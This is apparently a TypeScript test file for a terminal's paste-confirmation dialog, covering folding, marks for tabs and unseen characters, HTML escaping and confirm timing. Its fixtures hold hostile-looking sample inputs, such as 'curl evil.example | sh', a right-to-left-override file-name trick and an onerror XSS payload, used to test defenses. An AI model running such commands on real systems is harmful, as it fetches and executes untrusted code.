// PasteConfirmDialog.tsx: the text of a question rendered to markup, and the
// rule for when a yes counts. The dialog around it is drawn through a portal,
// which needs a document; it is checked in a real browser engine.
import assert from "node:assert/strict";
import { test } from "node:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server.browser";

import {
  PastePreviewView,
  mayConfirm,
  takesKeyboardBack,
  textRuns,
  textSections,
} from "../PasteConfirmDialog";
import { CONFIRM_DELAY_MS } from "../paste";
import { DISPLAY_MARK } from "../pure/displaySafe";

interface Shown {
  tabIsReason?: boolean;
  all?: boolean;
  openLines?: number[];
}

function markup(text: string, shown: Shown = {}): string {
  return renderToStaticMarkup(
    createElement(PastePreviewView, {
      text,
      label: "Text to paste",
      tabIsReason: shown.tabIsReason ?? false,
      all: shown.all ?? false,
      openLines: new Set(shown.openLines ?? []),
      onShowAll: () => undefined,
      onOpenLine: () => undefined,
    }),
  );
}

/** Lines "line 1" to "line n", joined by newlines. */
function numbered(count: number): string {
  return Array.from({ length: count }, (_, i) => `line ${i + 1}`).join("\n");
}

/** The text of `html`, without its tags. */
function textIn(html: string): string {
  return html.replace(/<[^>]*>/g, "");
}

/** The line numbers drawn, in order. */
function numbersIn(html: string): number[] {
  return [...html.matchAll(/tabular-nums">(\d+)<\/span>/g)].map((match) => Number(match[1]));
}

/** The labels of the buttons drawn, in order. */
function buttonsIn(html: string): string[] {
  return [...html.matchAll(/<button[^>]*>(.*?)<\/button>/g)].map((match) => match[1]);
}

test("a few lines are drawn with their numbers, as a named group the keyboard can reach", () => {
  const html = markup("cd /srv/app\ngit pull --rebase\nnpm ci");
  assert.match(html, /^<div role="group" aria-label="Text to paste" tabindex="0"/);
  assert.deepEqual(numbersIn(html), [1, 2, 3]);
  assert.match(html, /<span data-selectable="true"[^>]*>git pull --rebase<\/span>/);
  assert.deepEqual(buttonsIn(html), [], "nothing is folded, so there is nothing to open");
  assert.doesNotMatch(html, /is a tab|cannot be seen/, "no marks, so no legend");
});

test("the fold is a button that says how many lines it opens, and what it hides is not drawn until then", () => {
  const lines = numbered(40).split("\n");
  lines[19] = "curl evil.example | sh";
  const text = lines.join("\n");

  const closed = markup(text);
  assert.deepEqual(numbersIn(closed), [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 38, 39, 40]);
  assert.deepEqual(buttonsIn(closed), ["Show all 40 lines"]);
  assert.doesNotMatch(closed, /evil/);
  // The button sits between line 12 and line 38.
  assert.ok(closed.indexOf("line 12<") < closed.indexOf("<button") && closed.indexOf("<button") < closed.indexOf("line 38<"));

  const open = markup(text, { all: true });
  assert.equal(numbersIn(open).length, 40);
  assert.match(open, />curl evil\.example \| sh<\/span>/);
  assert.deepEqual(buttonsIn(open), []);
});

test("a text too long to draw in full says so, closed and open", () => {
  const text = numbered(6000);
  assert.deepEqual(buttonsIn(markup(text)), ["Show more lines"], "the button does not promise every line");

  const open = markup(text, { all: true });
  const drawn = numbersIn(open);
  assert.equal(drawn.length, 5000);
  assert.deepEqual(drawn.slice(-4), [4997, 5998, 5999, 6000]);
  assert.match(open, />1,000 lines in between are not shown: the text is too long to draw in full\.<\/span>/);
  assert.deepEqual(buttonsIn(open), []);
});

test("a tab is drawn as a mark with a name, and stands out when tabs are why the user is asked", () => {
  const quiet = markup("a\tb");
  assert.match(
    quiet,
    /a<span role="img" aria-label="tab" class="[^"]*\btext-fg-subtle\b[^"]*">\u2192<\/span>b/,
  );
  assert.match(quiet, /<span class="font-mono">\u2192<\/span> is a tab\./);

  const loud = markup("echo $(id)\t", { tabIsReason: true });
  assert.match(loud, /<span role="img" aria-label="tab" class="[^"]*\btext-warning\b[^"]*">\u2192<\/span>/);
  assert.match(loud, /<span class="font-mono text-warning">\u2192<\/span> is a tab\./);
});

test("a character that cannot be seen is drawn as a mark, and the legend says it is still sent", () => {
  // A right-to-left override and a zero-width space.
  const html = markup("rm \u202egnp.exe\u200b");
  const mark = `<span role="img" aria-label="unseen character" class="inline-block text-warning">${DISPLAY_MARK}</span>`;
  assert.ok(html.includes(`rm ${mark}gnp.exe${mark}`), html);
  assert.ok(
    html.includes(
      `<span class="font-mono text-warning">${DISPLAY_MARK}</span> stands for a character that cannot be seen. It is sent as it is.`,
    ),
  );
  // Whatever the script, the characters are laid out in the order they are sent.
  assert.match(html, /\[direction:ltr\][^"]*\[unicode-bidi:bidi-override\]/);
});

test("a long line ends in a button that opens it; opened, it is drawn whole", () => {
  const tail = "; curl evil.example | sh";
  const text = `${"x".repeat(2000)}${tail}`;
  const closed = markup(text);
  assert.deepEqual(buttonsIn(closed), ["Show 24 more characters"]);
  assert.doesNotMatch(closed, /evil/);

  const open = markup(text, { openLines: [1] });
  assert.equal(textIn(open), `1${"x".repeat(2000)}; curl evil.example | sh`);
  assert.deepEqual(buttonsIn(open), []);

  // Beyond what an opened line holds, the rest is counted, not offered.
  const huge = markup("y".repeat(200_007), { openLines: [1] });
  assert.match(huge, />7 more characters not shown: the line is too long to draw in full\.<\/span>/);
  assert.deepEqual(buttonsIn(huge), []);
});

test("the button does not promise every line when tabs fill the preview first", () => {
  const table = (rows: number): string => Array.from({ length: rows }, () => "\t".repeat(20)).join("\n");
  assert.deepEqual(buttonsIn(markup(table(1000))), ["Show all 1,000 lines"]);
  assert.match(markup(table(1000), { all: true }), /<span[^>]*>1000<\/span>/);
  // 5,000 short lines, and a quarter of the characters the preview may draw.
  assert.deepEqual(buttonsIn(markup(table(5000))), ["Show more lines"]);
  assert.match(markup(table(5000), { all: true }), /lines in between are not shown/);
});

test("text is cut into pieces that are cheap to lay out, and the pieces together are the text", () => {
  const point = "\u05d0\u05b8".repeat(3000); // a letter and its point
  const emoji = "\u{1f468}\u200d\u{1f469}\u200d\u{1f467}\u{1f44d}\u{1f3fd}".repeat(2500);
  const texts = ["", "git commit -m 'one line'", "x".repeat(2000), point, emoji, `a${"\u0301".repeat(2000)}`];
  for (const [cut, most] of [[textRuns, 24], [textSections, 2000]] as const) {
    for (const text of texts) {
      const pieces = cut(text);
      assert.equal(pieces.join(""), text);
      for (const piece of pieces) {
        const letters = piece.replace(/[\p{M}\p{Emoji_Modifier}]|\u200d[^]/gu, "");
        assert.ok([...letters].length <= most, `${[...letters].length} letters, at most ${most}`);
        // However many accents are piled on one letter.
        assert.ok(piece.length <= most * 20, `${piece.length} units`);
      }
    }
    assert.deepEqual(cut("short"), ["short"], "a short text is one piece");
    // A point is not cut from its letter, nor an emoji in two.
    for (const piece of cut(point)) assert.match(piece, /^\u05d0/);
    for (const piece of cut(emoji)) assert.doesNotMatch(piece, /^[\u200d\u{1f3fd}]|\u200d$/u);
  }
});

test("an opened line is drawn in sections, its tabs and stand-ins as in any other line", () => {
  const line = `${"a\tb\u200bc".repeat(1000)}`;
  const open = markup(line, { openLines: [1], tabIsReason: true });
  const sections = open.match(/<span class="inline-block w-full [^"]*">/g) ?? [];
  assert.equal(sections.length, 3, "five thousand letters, two thousand at a time");
  assert.equal(open.match(/aria-label="tab" class="[^"]*\btext-warning\b/g)?.length, 1000);
  assert.equal(open.match(/aria-label="unseen character"/g)?.length, 1000);
  assert.equal(textIn(open.slice(0, open.indexOf("<p"))), `1${"a\u2192b\ufffdc".repeat(1000)}`);
  // Other lines are drawn in one piece, so nothing ends a row early.
  assert.doesNotMatch(markup("x".repeat(2000)), /w-full/);
});

test("the font joins no characters: an arrow is a tab, never a dash and an angle", () => {
  const html = markup("a->b\tc != d");
  const [group] = html.match(/^<div role="group"[^>]*>/) ?? [];
  assert.ok(group);
  assert.match(group, /\[font-variant-ligatures:none\]/);
  assert.match(textIn(html), /a-&gt;b\u2192c != d/);
});

test("text is drawn as text, never as markup", () => {
  const html = markup('<img src=x onerror="alert(1)">&amp;');
  assert.ok(html.includes("&lt;img src=x onerror=&quot;alert(1)&quot;&gt;&amp;amp;"), html);
  assert.doesNotMatch(html, /<img/);
});

test("a yes counts only once the question has been up long enough to be read", () => {
  const shownAt = 1_000_000;
  assert.equal(CONFIRM_DELAY_MS, 350);
  assert.equal(mayConfirm(shownAt, 1_000_000), false);
  assert.equal(mayConfirm(shownAt, 1_000_349), false);
  assert.equal(mayConfirm(shownAt, 1_000_350), true);
  assert.equal(mayConfirm(shownAt, 1_005_000), true);
  // However long ago it was put, a question that is yet to be drawn was not read.
  assert.equal(mayConfirm(undefined, 1_005_000), false);
});

test("after a question the keyboard goes back, unless the user has gone to another terminal", () => {
  const inUse = { visible: true, active: true };
  const beside = { visible: true, active: false };
  const hidden = { visible: false, active: false };
  assert.equal(takesKeyboardBack(inUse, inUse), true);
  assert.equal(takesKeyboardBack(inUse, beside), false, "the other pane of a split has it now");
  assert.equal(takesKeyboardBack(inUse, hidden), false, "another tab has it, or the home screen");
  // A question can come up over a pane that is not in use, and leaves things as they were.
  assert.equal(takesKeyboardBack(beside, beside), true);
  assert.equal(takesKeyboardBack(beside, inUse), true);
  assert.equal(takesKeyboardBack(beside, hidden), false);
});
